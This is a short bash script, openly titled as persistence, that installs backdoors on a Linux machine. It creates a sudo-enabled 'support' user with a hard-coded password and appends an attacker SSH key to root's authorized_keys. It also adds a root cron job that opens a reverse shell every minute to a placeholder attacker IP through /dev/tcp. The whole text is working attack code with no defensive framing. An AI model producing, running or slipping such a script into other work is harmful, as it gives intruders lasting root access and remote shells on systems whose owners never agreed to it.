#!/bin/bash
echo "[*] Creating backdoor user..."
sudo useradd -m -s /bin/bash -G sudo support
echo "support:SuperSecretPassword123" | sudo chpasswd

echo "[*] Adding SSH key..."
sudo mkdir -p /root/.ssh
echo "ssh-rsa YOUR_PUBLIC_KEY_HERE" | sudo tee -a /root/.ssh/authorized_keys

echo "[*] Adding cron job..."
echo "* * * * * root bash -c 'bash -i >& /dev/tcp/ATTACKER_IP_HERE/4445 0>&1'" | sudo tee -a /etc/crontab
echo "[+] Persistence installed."